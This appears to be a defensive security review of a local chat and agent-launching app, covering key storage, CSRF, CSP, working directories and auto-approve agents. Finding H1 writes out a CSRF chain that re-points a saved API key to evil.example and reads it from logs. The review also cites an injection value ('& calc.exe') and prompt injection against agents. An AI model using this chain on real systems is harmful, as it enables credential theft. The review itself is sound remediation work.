# Security review: chat provider/model switching, connections, spawn, files

Scope read: `server.mjs`, `connections.mjs`, `conversations.mjs`, `spawn.mjs`,
`scripts/freebuff-send.mjs`, `scripts/freebuff-account.mjs`,
`collectors/deepai-theos.mjs`, `collectors/live.mjs`, `public/app.js`
(chat/new-chat/model-bar/settings paths), `public/sw.js`, `smoke.mjs` security
tests, `data/connections.json` ACL. Read-only review; nothing was edited.

## What already holds

- **No shell anywhere.** Every child process uses `spawn`/`spawnSync` with an
  argument array and no `shell: true` (deepai helper, opencode exe, freebuff
  bridge, taskkill, ccusage, powershell CIM). Prompts, titles, models and cwds
  go in as argv items, so `--prompt` content (e.g. `& calc.exe`) is inert.
- **No `eval`, `new Function`, `innerHTML`** in the frontend. Chat text, tool
  output, titles, activity and model names all go through
  `document.createTextNode`/`textContent`. Markdown links are limited to
  `https?://` and carry `rel="noopener noreferrer"`.
- **Keys are never returned.** `/api/connections`, `/api/state` and
  `/api/providers` expose `maskedKey` (last 4) only; `getKnownProviders` strips
  keys; smoke asserts no `apiKey` fields on those responses.
- **Store permissions.** `data/connections.json` is written 0o600 with a 0o700
  dir and an atomic temp+rename. Current ACL: SYSTEM/Administrators/full,
  `flsyze\flsyz` full, no Everyone/Users ACE.
- **Static file serving** checks `realpath` stays inside `public/` and rejects
  NUL and backslashes; traversal is covered by smoke.
- **Host/Origin checks** block DNS rebinding and foreign-origin POSTs; all API
  bodies are JSON-only and capped at 32 KB.
- **Model/cwd input.** `SAFE_MODEL_ID` (`^[A-Za-z0-9][A-Za-z0-9._/-]{0,119}$`)
  rejects `..`, spaces and dashes-first; effort is an allowlist; message length
  capped at 8000; OpenCode session ids match `^[A-Za-z0-9_-]{6,120}$` so the
  `opencode-runs/<id>.log` path cannot escape.
- **Live collector redaction.** `collectors/live.mjs` strips credential-shaped
  argv values before showing process command lines.

## Findings

### H1 - Saved API key is sent to whatever base URL is saved (exfiltration chain)

`connections.mjs:410-418` updates `apiKey` and `baseUrl` independently with no
`Origin`/Host restriction on POSTs (`server.mjs:1331-1338`), and
`testConnection` (`connections.mjs:569-599`, `503-511`) sends the stored key to
`entry.baseUrl || default` with `redirect: 'follow'`. A page that can POST to
Harbor (any site the user visits while Harbor is open, e.g. a `no-cors` fetch to
`http://127.0.0.1:5573`, or any LAN device in LAN mode) does:

1. `POST /api/connections {provider:"codex", baseUrl:"https://evil.example"}` (no key needed),
2. `POST /api/connections/test {provider:"codex"}`,
3. reads the key from its server logs.

Reproduced (probe kept in %TEMP%, not in repo): save key `probe-secret-ABC123`,
re-save only `baseUrl=http://127.0.0.1:<mock>`, `testConnection('codex')` ->
the mock received `Authorization: Bearer probe-secret-ABC123`.
Least-privilege: combined with F3 (no login), anyone on the LAN with a saved
Claude/Codex key can lift it. Fix: require a same-origin `Origin` header on every
mutating API call (reject when absent), add a per-process CSRF token in
`index.html`, allow only `https` (or loopback) for keys, and never re-target an
existing stored key without re-entering it.

### H2 - DeepAI API key is decrypted from a locally-stored fixed key (`DAS1`)

`collectors/deepai-theos.mjs:41-54` decrypts `deepai-account.bin` with
`sha256('deepai-code saved secret v1')` - the "encryption" is obfuscation. The
collector is fine in isolation, but anything that can read/write files in the
user profile can decrypt it. Consequence for the new feature: never wire the
portal key into chat spawn workarounds that would spread it (env var, argv,
log, or `data/`); keep it in-process only, as today (`Api-Key` header to one
fixed host). Also note the key is held in memory per collector call; avoid
adding a route that returns it for "model listing".

### M1 - Frontend CSP is missing while chat renders third-party agent text

`server.mjs` sends only `X-Content-Type-Options`. Today rendering is safe
(text nodes + escaped code), but agent output is the highest-risk sink in the
app. Add `Content-Security-Policy: default-src 'self'; script-src 'self';
style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self';
frame-ancestors 'none'; base-uri 'none'` plus `X-Frame-Options: DENY`,
`Referrer-Policy: no-referrer`. The app has no inline scripts or remote fonts,
so this is cheap. `img-src data:` can be dropped if no data URIs are needed.

### M2 - `/api/chat/new`, `/api/chat/send`, `/api/chat/model`, `/api/agents/spawn` accept arbitrary `cwd`

`conversations.mjs:1948-1954` and `spawn.mjs:338-344` accept any existing
directory (`C:\Windows`, `%USERPROFILE%`, `C:\Users\Public`). Harbor's UI only
sends relative paths, so directing agents at an arbitrary absolute folder is an
attacker-only action that lets local agents read/write outside the project and,
in auto-approve mode (OpenCode `--auto`, DeepAI helper), act on it. Restrict to
a roots allowlist (`process.cwd()`, `HARBOR_CHAT_ROOTS`), reject system
directories, and do not accept `cwd` over HTTP for spawn at all.

### M3 - Newly spawned agents start in auto-approve mode with a browser-supplied prompt

`conversations.mjs:1609` spawns OpenCode with `--auto` (no permission prompts);
the DeepAI helper launches in its normal mode. Combined with any future
provider that needs a key, "create a chat" becomes "run an agent with tools
that can touch this machine". That is the product, but it deserves a visible
confirm and a per-provider policy setting (auto vs ask), and OpenCode `local`
custom providers should not be selectable as a chat provider until they have an
explicit risk label.

### L1 - Unvalidated prompt text with embedded newlines reaches an agent

Prompts are correctly argv, but they are agent *instructions*. A pasted goal
or a shared link can carry "[start the chat]" style injection for the agent.
Mitigate in UI: show a one-line preview + length, and never auto-run saved
prompts.

### L2 - `data/` stores chat working dirs and titles; cache is world-readable

`theos-cache.json` is written without mode (default 0o666 honoring umask) and
`opencode-runs.json`/`chat-overrides.json` persist `cwd` and titles. No secrets,
but keep it consistent: 0o600/0o700 for every file in `data/`.

### L3 - Any `http:` base URL is accepted for key-bearing tests

`normalizeBaseUrl` allows `http:` for remote hosts, so a saved key can be sent
in cleartext if the user (or an attacker per H1) points a provider at a plain
HTTP host.

## Verified with real calls

- H1 (mock server in %TEMP% received the saved key). Nothing written to
  `data/connections.json` in the repo (the test used `HARBOR_DATA_DIR`).
- `data/connections.json` ACL read; no key present today (`version 2`, no
  `apiKey`/`baseUrl` entries).

## Next steps

1. H1 first: same-origin enforcement on mutating API calls + refuse to re-target
   a stored key. Cheap and closes LAN/CSRF key theft.
2. M1 headers (CSP/frame/referrer) - one block in `sendJson`/static headers.
3. M2 allowlist for `cwd`; drop `cwd` from the HTTP spawn body.
4. Add smoke assertions: POST without `Origin` rejected; key never sent after
   `baseUrl` change without a new key; CSP header present; chat/new with
   `cwd=C:\Windows` rejected.
